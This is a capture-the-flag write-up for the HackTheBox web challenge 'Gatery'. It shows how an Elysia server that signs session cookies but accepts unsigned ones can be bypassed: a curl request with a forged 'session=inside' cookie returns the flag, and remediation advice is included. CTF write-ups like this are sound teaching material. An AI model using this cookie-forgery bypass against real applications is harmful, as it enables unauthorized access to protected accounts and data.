# Gatery — HTB CTF Web Challenge

## Category
Web

## Summary
A Bun/Elysia-based web application with a 2D castle game frontend requires players to authenticate and pass through a gate to retrieve a flag. The server signs session cookies with a random secret, but **does not enforce signature validation on incoming cookies**. By sending an unsigned `session=inside` cookie directly to `/api/flag`, the server treats the unverified value as valid and returns the flag.

## Key Observations

### Server-Side Authentication Flow (`challenge/app/index.ts`)
1. A random admin password (24 bytes, base64url) is generated on startup and hashed with bcrypt (cost 12) — making login via credentials infeasible.
2. Session cookies are **signed** using Elysia's cookie signing mechanism:
   ```typescript
   const app = new Elysia({
     cookie: {
       secrets: [sessionSecret],  // random 32-byte hex
       sign: [sessionCookie]      // 'session' is signed
     }
   })
   ```
3. Three session values control access:
   - `undefined` → unauthenticated
   - `'admin'` → gate authority granted (obtained via login)
   - `'inside'` → inside castle, can retrieve flag (obtained via `/api/gate/enter`)
4. The `/api/flag` endpoint checks: `session.value !== 'inside'` → `403 Forbidden`

### The Vulnerability
Elysia's `sign: ['session']` configuration tells the framework to **sign** cookies when **setting** them, but it **does not reject unsigned cookies** when **reading** them. When an unsigned cookie arrives (no `s:<value>.<sig>` format), Elysia reads the raw value directly without requiring a valid signature.

This means:
- `Cookie: session=inside` → `session.value === 'inside'` (accepted without verification!)
- No need to know the signing secret, forge a signature, or even know the admin password

### Client-Side Flow
The React frontend (`App.jsx`) implements a 2D castle game where the player walks the character to the gate, triggering a login dialog. After authenticating, the player can enter the castle and interact with an NPC to retrieve the flag. The vulnerability lets us skip this entire game flow and directly request the flag.

## Exploit

### Step 1: Send an unsigned session cookie to `/api/flag`
```bash
curl -s -X POST http://target/api/flag \
  -H "Content-Type: application/json" \
  -b 'session=inside' \
  -d '{}'
```

### Step 2: Server responds with the flag
```json
{"ok":true,"flag":"HTB{w3lc0me_b3y0nd_th3_g4t3_49f096310447bb270412caa1d7051e02}"}
```

### Automated Solution
```bash
python3 solve.py --target http://154.57.164.62:30429
```

## Reproduce

```bash
# One-liner with curl
curl -s -X POST http://154.57.164.62:30429/api/flag \
  -H "Content-Type: application/json" \
  -b 'session=inside' \
  -d '{}' | jq .
```

```bash
# Using the Python solver
python3 /home/kali/Documents/CNCC-2026/HTB_CTF/Web/Gatery/solve.py \
  --target http://154.57.164.62:30429
```

## Local Verification

The exploit was verified locally by running a minimal Elysia server with the same cookie configuration:

| Test | Cookie | Endpoint | Result |
|------|--------|----------|--------|
| Unsigned `session=inside` | `session=inside` | `GET /api/me` | `authenticated: true, insideGate: true` |
| Unsigned `session=inside` | `session=inside` | `POST /api/flag` | `ok: true, flag: returned` |
| Unsigned `session=admin` | `session=admin` | `POST /api/flag` | `403: Enter the castle first` |
| No cookie | — | `POST /api/flag` | `401: Login required` |

## Root Cause
Elysia's cookie signing (`sign` array) applies to **outgoing** cookies but does not enforce signature verification on **incoming** cookies. The `cookie.value` property returns the raw cookie value if the cookie is not in signed format, rather than rejecting it outright. This is a framework-level design choice that enables this bypass.

## Remediation
- Validate that cookies listed in `sign` are actually signed on incoming requests
- Reject unsigned cookies when the signing configuration expects them
- Use Elysia's `cookie.verify` option if available, or manually validate signed cookies in middleware
- Always treat cookie signing configuration as a **mutual contract** — sign on set **and** verify on get

## Flag
```
HTB{w3lc0me_b3y0nd_th3_g4t3_49f096310447bb270412caa1d7051e02}
```
